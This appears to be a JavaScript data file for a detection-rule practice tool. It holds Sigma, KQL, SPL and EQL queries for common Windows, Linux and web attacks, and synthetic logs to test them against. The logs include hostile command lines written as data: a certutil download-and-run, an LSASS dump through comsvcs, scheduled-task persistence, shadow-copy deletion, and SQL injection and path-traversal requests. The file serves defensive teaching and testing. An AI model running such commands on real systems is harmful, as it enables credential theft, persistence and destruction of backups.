(function (root) {
  const CF = root.CF; const R = String.raw;
  CF.HOME = 'spl'; // the language shown first: spl, kql, eql or sigma
  CF.EXAMPLES = [
    { name: 'Hidden PowerShell command', lang: 'sigma', text: R`title: PowerShell With Encoded Command
status: experimental
description: Finds PowerShell started with an encoded command, which often hides malware
tags:
    - attack.execution
    - attack.t1059.001
logsource:
    category: process_creation
    product: windows
detection:
    selection:
        Image|endswith:
            - '\powershell.exe'
            - '\pwsh.exe'
        CommandLine|contains:
            - ' -enc '
            - ' -EncodedCommand '
    filter_admin_tool:
        ParentImage|endswith: '\ccmexec.exe'
    condition: selection and not filter_admin_tool
falsepositives:
    - Some admin tools
level: high` },
    { name: 'Office starts a shell', lang: 'kql', text: R`DeviceProcessEvents
| where InitiatingProcessFileName in~ ("winword.exe", "excel.exe", "outlook.exe")
| where FileName in~ ("cmd.exe", "powershell.exe", "wscript.exe", "mshta.exe")
| project Timestamp, DeviceName, AccountName, ProcessCommandLine` },
    { name: 'Password guessing (many failed sign-ins)', lang: 'spl', text: R`index=wineventlog source="XmlWinEventLog:Security" EventCode=4625
| bin _time span=5m
| stats count by IpAddress, _time
| where count > 10` },
    { name: 'One address tries many accounts (password spray)', lang: 'kql', text: R`SecurityEvent
| where EventID == 4625
| summarize Accounts = dcount(TargetUserName) by IpAddress, bin(TimeGenerated, 10m)
| where Accounts >= 5` },
    { name: 'LSASS memory dump with comsvcs', lang: 'eql', text: R`process where event.type == "start" and
  process.name : "rundll32.exe" and
  process.command_line : "*comsvcs*" and
  process.command_line : ("*MiniDump*", "*#24*")` },
    { name: 'Program added to a Run key', lang: 'spl', text: R`index=win source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=13 TargetObject="*\\CurrentVersion\\Run\\*"
NOT Image IN ("*\\msiexec.exe", "*\\OneDriveSetup.exe")
| table _time, Computer, Image, TargetObject, Details` },
    { name: 'Failed SSH logins on Linux', lang: 'sigma', text: R`title: Many Failed SSH Logins
name: failed_ssh
status: experimental
logsource:
    product: linux
    service: sshd
detection:
    keywords:
        - 'Failed password'
    condition: keywords
level: low
---
title: SSH Password Guessing
status: experimental
correlation:
    type: event_count
    rules:
        - failed_ssh
    group-by:
        - SourceIp
    timespan: 5m
    condition:
        gte: 8
level: medium` },
    { name: 'SQL injection in web logs', lang: 'sigma', text: R`title: SQL Injection Attempt
status: experimental
tags:
    - attack.initial_access
    - attack.t1190
logsource:
    category: webserver
detection:
    selection:
        cs-uri-query|contains:
            - 'union select'
            - 'union%20select'
            - "' or 1=1"
            - '%27%20or%20'
    condition: selection
level: medium` },
    { name: 'Download, then run (EQL sequence, two steps)', lang: 'eql', text: R`sequence by host.id with maxspan=2m
  [network where process.name : "certutil.exe"]
  [process where event.type == "start" and process.parent.name : "certutil.exe"]` }
  ];

  /* ---------- sample logs for testing rules and for practice ---------- */
  const U = 'C:\\Users\\', S = 'C:\\Windows\\System32\\', PS = S + 'WindowsPowerShell\\v1.0\\powershell.exe';
  const T = (m, s) => `2026-12-20T09:${String(m).padStart(2, '0')}:${String(s || 0).padStart(2, '0')}Z`;
  const P = (id, m, Computer, User, ParentImage, Image, CommandLine, note) => ({ _id: id, _time: T(m), _note: note, Computer, User, ParentImage, Image, CommandLine });
  const L = (id, m, s, EventID, TargetUserName, IpAddress, LogonType, note) => ({ _id: id, _time: T(m, s), _note: note, Computer: 'DC01', EventID, TargetUserName, IpAddress, LogonType });
  const X = (id, m, s, SourceIp, User, Message, note) => ({ _id: id, _time: T(m, s), _note: note, Computer: 'web01', ProcessName: 'sshd', SourceIp, User, Message });
  const W = (id, m, ip, method, stem, query, status, ua, note) => ({ _id: id, _time: T(m), _note: note, 'c-ip': ip, 'cs-method': method, 'cs-uri-stem': stem, 'cs-uri-query': query, 'c-uri': stem + (query ? '?' + query : ''), 'sc-status': status, 'cs-user-agent': ua });
  CF.DATASETS = {
    process: { name: 'Windows processes', category: 'process_creation', events: [
      P('P1', 1, 'WS-01', 'CORP\\asha', 'C:\\Windows\\explorer.exe', 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE', '"WINWORD.EXE" /n "C:\\Users\\asha\\Documents\\report.docx"'),
      P('P2', 2, 'WS-01', 'CORP\\asha', 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE', PS, 'powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA', 'Word started hidden, encoded PowerShell'),
      P('P3', 4, 'WS-02', 'CORP\\ravi', 'C:\\Windows\\explorer.exe', S + 'cmd.exe', 'cmd.exe'),
      P('P4', 5, 'WS-02', 'CORP\\ravi', S + 'cmd.exe', S + 'whoami.exe', 'whoami /all'),
      P('P5', 7, 'SRV-01', 'NT AUTHORITY\\SYSTEM', 'C:\\Windows\\CCM\\CcmExec.exe', PS, 'powershell.exe -NoProfile -EncodedCommand RwBlAHQALQBTAGUAcgB2AGkAYwBlAA==', 'A normal admin tool that also uses encoded commands'),
      P('P6', 9, 'WS-03', 'CORP\\meena', S + 'cmd.exe', S + 'certutil.exe', 'certutil.exe -urlcache -split -f http://203.0.113.45/a.txt C:\\Users\\Public\\a.exe', 'certutil used to download a file'),
      P('P7', 11, 'WS-03', 'CORP\\meena', S + 'cmd.exe', 'C:\\Users\\Public\\a.exe', 'C:\\Users\\Public\\a.exe', 'The downloaded file runs from a public folder'),
      P('P8', 12, 'WS-03', 'CORP\\meena', 'C:\\Users\\Public\\a.exe', S + 'rundll32.exe', 'rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Users\\Public\\l.dmp full', 'Dumps LSASS memory'),
      P('P9', 14, 'WS-04', 'CORP\\kiran', 'C:\\Windows\\explorer.exe', S + 'certutil.exe', 'certutil.exe -hashfile C:\\Users\\kiran\\setup.msi SHA256', 'Normal use of certutil'),
      P('P10', 16, 'WS-03', 'CORP\\meena', S + 'cmd.exe', S + 'schtasks.exe', 'schtasks /create /tn Updater /tr C:\\Users\\Public\\a.exe /sc onlogon', 'Makes the malware start at every sign-in'),
      P('P11', 18, 'SRV-02', 'CORP\\svc_backup', S + 'services.exe', S + 'svchost.exe', 'svchost.exe -k netsvcs'),
      P('P12', 20, 'WS-03', 'CORP\\meena', S + 'cmd.exe', S + 'vssadmin.exe', 'vssadmin.exe delete shadows /all /quiet', 'Deletes backups, a ransomware sign'),
      P('P13', 21, 'WS-05', 'CORP\\divya', 'C:\\Windows\\explorer.exe', PS, 'powershell.exe'),
      P('P14', 23, 'SRV-02', 'CORP\\svc_backup', S + 'cmd.exe', S + 'vssadmin.exe', 'vssadmin.exe list shadows', 'The backup job checks its copies')
    ] },
    logon: { name: 'Windows sign-ins', category: 'security', events: [
      ...Array.from({ length: 12 }, (_, i) => L('L' + (i + 1), 30, i * 5, 4625, 'admin', '203.0.113.45', 3, 'Password guessing against one account')),
      L('L13', 31, 10, 4624, 'admin', '203.0.113.45', 3, 'The guess worked'),
      L('L14', 33, 0, 4625, 'asha', '10.0.0.21', 2, 'A normal typing mistake'), L('L15', 33, 20, 4624, 'asha', '10.0.0.21', 2),
      ...['asha', 'ravi', 'meena', 'kiran', 'divya', 'svc_backup'].map((u, i) => L('L' + (16 + i), 40, i * 9, 4625, u, '198.51.100.7', 3, 'Password spray: one address, many accounts')),
      L('L22', 45, 0, 4624, 'ravi', '10.0.0.22', 10), L('L23', 46, 0, 4624, 'admin', '203.0.113.45', 10, 'Remote Desktop from the attacker address'),
      L('L24', 47, 0, 4720, 'helpdesk2', '-', '', 'A new account was created'), L('L25', 48, 0, 1102, '', '-', '', 'The audit log was cleared')
    ] },
    linux: { name: 'Linux sign-ins', category: 'linux_auth', events: [
      ...Array.from({ length: 9 }, (_, i) => X('S' + (i + 1), 10, i * 6, '203.0.113.45', i % 2 ? 'root' : 'admin', `Failed password for ${i % 2 ? 'root' : 'invalid user admin'} from 203.0.113.45 port ${52100 + i} ssh2`, 'SSH password guessing')),
      X('S10', 12, 0, '10.0.0.12', 'analyst1', 'Failed password for analyst1 from 10.0.0.12 port 40020 ssh2', 'A typing mistake'), X('S11', 12, 9, '10.0.0.12', 'analyst1', 'Accepted publickey for analyst1 from 10.0.0.12 port 40022 ssh2'),
      X('S12', 14, 0, '203.0.113.45', 'root', 'Accepted password for root from 203.0.113.45 port 52199 ssh2', 'root sign-in from the attacker')
    ] },
    web: { name: 'Web server', category: 'webserver', events: [
      W('W1', 1, '10.0.0.30', 'GET', '/index.php', '', 200, 'Mozilla/5.0'), W('W2', 2, '10.0.0.31', 'GET', '/products', 'id=14', 200, 'Mozilla/5.0'),
      W('W3', 3, '203.0.113.45', 'GET', '/products', 'id=14%27%20or%201=1--', 500, 'sqlmap/1.8', 'SQL injection'), W('W4', 4, '203.0.113.45', 'GET', '/products', 'id=14%20UNION%20SELECT%20user,pass', 200, 'sqlmap/1.8', 'SQL injection that got an answer'),
      W('W5', 5, '198.51.100.7', 'GET', '/download', 'file=../../../../etc/passwd', 200, 'curl/8.5', 'Path traversal'), W('W6', 6, '10.0.0.32', 'GET', '/union-news', 'q=select+committee', 200, 'Mozilla/5.0', 'Normal words that look like SQL'),
      W('W7', 7, '10.0.0.33', 'POST', '/login', '', 302, 'Mozilla/5.0'), W('W8', 8, '198.51.100.7', 'GET', '/admin', '', 403, 'curl/8.5'), W('W9', 9, '10.0.0.34', 'GET', '/missing', '', 404, 'Mozilla/5.0')
    ] }
  };
})(globalThis);
